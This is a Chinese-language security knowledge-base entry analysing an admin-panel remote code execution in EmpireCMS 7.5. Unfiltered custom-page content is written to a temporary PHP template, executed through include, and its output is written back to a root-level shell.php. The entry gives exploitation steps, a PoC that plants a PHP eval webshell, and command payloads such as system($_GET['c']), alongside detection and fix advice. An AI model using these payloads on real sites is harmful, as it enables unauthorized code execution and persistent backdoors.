---
id: web-php-rce-empirecms-admin-adduserpage-pagetext-include-ob-write-shell
title: 帝国CMS 7.5 后台「增加自定义页面」：pagetext 未过滤写入 e/data/tmp 模板并被 include 执行，ob_get_contents 捕获输出再回写根目录 shell.php
type: scenario
domain: web
path: web/php/rce
technique: empirecms-adduserpage-pagetext-template-include-ob-capture-write
tags:
- php
- empirecms
- rce
- template-include
- ob-get-contents
- admin
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1275
  verified_at: '2026-12-14T22:32:36+08:00'
  notes: 已对照原文正文与代码片段核对（原文 15 处图片为外链 static.zybuluo.com，本地无图，无法读图，按正文与代码片段核对）：e/admin/ecmscom.php:48 入口 AddUserpage、path/pagetext 流程、RepPhpAspJspcode 在 public_r[candocode] 为空时等效不过滤、ReUserpage（functions.php 4281 行）DoFileMKDir 根目录建 shell.php、InfoNewsBq（2469-2496 行）经 WriteFiletext 写 e/data/tmp 模板并附 AddCheckViewTempCode、入口定义 InEmpireCMS 后 include+ob_get_contents 捕获输出回写根目录 shell.php、eval 无参时回写为空文件，均与原文一致；无来源字段，domain/path 一致（web/php/rce），标题/别名/正文无比赛名。未验证点：图片不可读，ob_start/include 的具体调用行与 PoC 为按正文语义构造，confidence medium 合理；PoC 未复跑。
url: /docs/web/php/rce/web-php-rce-empirecms-admin-adduserpage-pagetext-include-ob-write-shell/
draft: false
kb_aliases:
- AddUserpage 后台 RCE
- EmpireCMS 增加自定义页面 getshell
- InfoNewsBq 写模板
- ob_get_contents 写 shell.php
- RepPhpAspJspcode candocode 默认空
- 帝国CMS 7.5 后台 RCE
---

## 一句话结论

帝国CMS 7.5 后台「增加自定义页面」入口 `AddUserpage` 接收 `path` 与 `pagetext`：`RepPhpAspJspcode` 在默认 `public_r[candocode]` 为空时并不真正过滤 PHP 标签，`pagetext` 原样经 `ReUserpage`/`InfoNewsBq` 写入 `e/data/tmp` 下的 `.php` 模板文件（附加 `AddCheckViewTempCode()` 权限代码，不能直接 URL 访问），随后该模板被 `include` 执行；入口定义了 `InEmpireCMS` 常量，流程用 `ob_start()` + `include` + `ob_get_contents()` 捕获模板输出并返回，`ReUserpage` 再把这段输出写入根目录下 `path` 指定的 `shell.php`。提交会 echo 出木马代码的 `pagetext` 即可把 webshell 写进根目录；若提交的是无输出的 payload（如 `<?php @eval($_REQUEST[hpdoger]);?>`），根目录 `shell.php` 就是空文件——它只是被回写的执行输出，不是原样写入的木马。

## 原理

- **入口与参数流**：`e/admin/ecmscom.php`（约 48 行）按 `enews` 分发到 `AddUserpage`，重点处理 `path`、`pagetext` 两个参数。
- **RepPhpAspJspcode 实际不过滤**：该函数本意是对 `pagetext` 里的 `<?`、`<%` 等 PHP/ASP/JSP 标签做实体化转义，但 `if(!$public_r[candocode])` 分支里的替换在默认配置下等效恒等，`public_r[candocode]` 默认为空时函数直接返回原始 `pagetext`；官方修复即把 `$public_r[candocode]` 设为 `true` 开启过滤。
- **两次落盘**：
  1. `ReUserpage`（`e/class/functions.php` 约 4281 行）：取程序根目录路径拼接 `path`，经 `DoFileMKDir` 在根目录建出目标文件（如 `shell.php`，此时为空）。
  2. `InfoNewsBq`（`e/class/functions.php` 约 2469–2496 行）：`$file` 以 `.php` 结尾，`WriteFiletext($filepath,$string)` 仅做 `stripSlashes` 后 `fopen/fputs`，无任何内容过滤，把 `pagetext`（`$indextext`）写进 `e/data/tmp` 的模板文件，并同时写入 `AddCheckViewTempCode()` 生成的权限校验代码，所以该模板不能直接通过 URL 访问执行。
- **include + 输出缓冲回写**：入口已定义 `InEmpireCMS` 常量，流程进入 `ob_start(); include($file); $string = ob_get_contents();` 分支——模板内的 PHP 在 include 时被执行，输出进入缓冲区；`$string` 返回给 `ReUserpage` 后被写入第一步建好的根目录 `shell.php`。因此「根目录出现 shell.php」只是表面现象，真正发生的是模板 include 时的 RCE，根目录文件内容是可观测的执行输出：写 `phpinfo()` 会得到完整 phpinfo 页面；写 `<?php @eval($_REQUEST[hpdoger]);?>` 因请求未带参数、eval 无输出，回写出来就是 0 字节空文件。
- **前提**：需要有效后台会话（能访问「增加自定义页面」功能）；`public_r[candocode]` 为空（默认）；`e/data/tmp` 与根目录对 PHP 进程可写。

## 触发条件

- 目标为 EmpireCMS 7.5（后台 `ecmscom.php` 的 `AddUserpage` 分支存在，`RepPhpAspJspcode` 未在 candocode 为空时过滤）。
- 攻击者已取得管理员后台会话（后台功能型漏洞）。
- `public_r[candocode]` 保持默认空值，且可写 `e/data/tmp` 与 Web 根目录。
- `pagetext` 能在被 include 时产生输出（echo/print/命令回显），输出才能被 `ob_get_contents` 捕获并写入根目录文件。

## 利用步骤

1. 登录后台，进入「增加自定义页面」功能（`AddUserpage` 入口）。
2. `path` 填 `shell.php`（相对程序根目录），`pagetext` 填会 echo 木马代码的 PHP，例如 `<?php echo '<?php @eval($_REQUEST[hp]);?>';?>`；也可填 `<?php echo \`id\`;?>` 验证命令执行。
3. 提交后：`pagetext` 写入 `e/data/tmp` 模板 → 模板被 include 执行 → echo 出的木马代码进入输出缓冲 → `ReUserpage` 把缓冲内容写入根目录 `shell.php`。
4. 访问 `http://target/shell.php?hp=phpinfo();` 验证 webshell 生效。
5. 备选思路：`pagetext` 本身写 `<?php system($_GET['c']);?>` 等带参 payload，利用 include 时的直接执行；注意输出会同步覆盖根目录 `shell.php` 的内容。

## PoC

```php
<?php echo '<?php @eval($_REQUEST[hp]);?>'; ?>
```

- 提交到「增加自定义页面」的 `pagetext`，`path=shell.php`；提交后根目录生成含 `<?php @eval($_REQUEST[hp]);?>` 的 `shell.php`。
- 反例对比：`pagetext` 填 `<?php @eval($_REQUEST[hpdoger]);?>`（原文作者先尝试的写法）时，include 阶段因无参数不产生输出，回写到根目录的 `shell.php` 为 0 字节——据此可判断落盘内容来自 `ob_get_contents` 而非原样 `pagetext`。

## 变体与关联

- 关联（同文另一条后台链）：[[web-php-rce-empirecms-admin-template-plan-php-webshell]]——「增加首页方案」把模板内容存入 `enewsindexpage.temptext`（`eaddslashes2` 仅加斜杠），启用方案时 `NewsBq` 写出 `e/data/tmp/index.php` 并被包含，配合复杂变量绕过 `addslashes` 写 `e/admin/template/shell.php`。
- 变体：任何后台「模板内容入库 → 写临时 .php → include」的功能点，若后续有 `ob_get_contents` 回写逻辑，都可用「echo 木马」把临时模板的 RCE 转成可长期访问的文件。
- 边界：需要后台管理员权限（与前台漏洞相比利用门槛高，但拿到后台后可稳定落盘）；若站点已把 `candocode` 设为 true 开启过滤则本链失效。

## 检测与防御

- 配置：将 `$public_r[candocode]` 设为 `true`（官方修复），开启模板内容 PHP 标签实体化过滤。
- 权限：最小化后台管理员数量与权限；管理后台加 IP 白名单/MFA，降低后台会话被攻破的概率。
- 文件监控：监控 Web 根目录与 `e/data/tmp/`、`e/admin/template/` 下新增 `.php` 文件及内容变更（尤其含 `eval`/`$_REQUEST` 的文件）。
- 代码审计：排查 `WriteFiletext`/`InfoNewsBq`/`ReUserpage` 这类「用户输入直写模板 + include + ob_get_contents」组合；模板写文件后应只落数据区、不可执行。
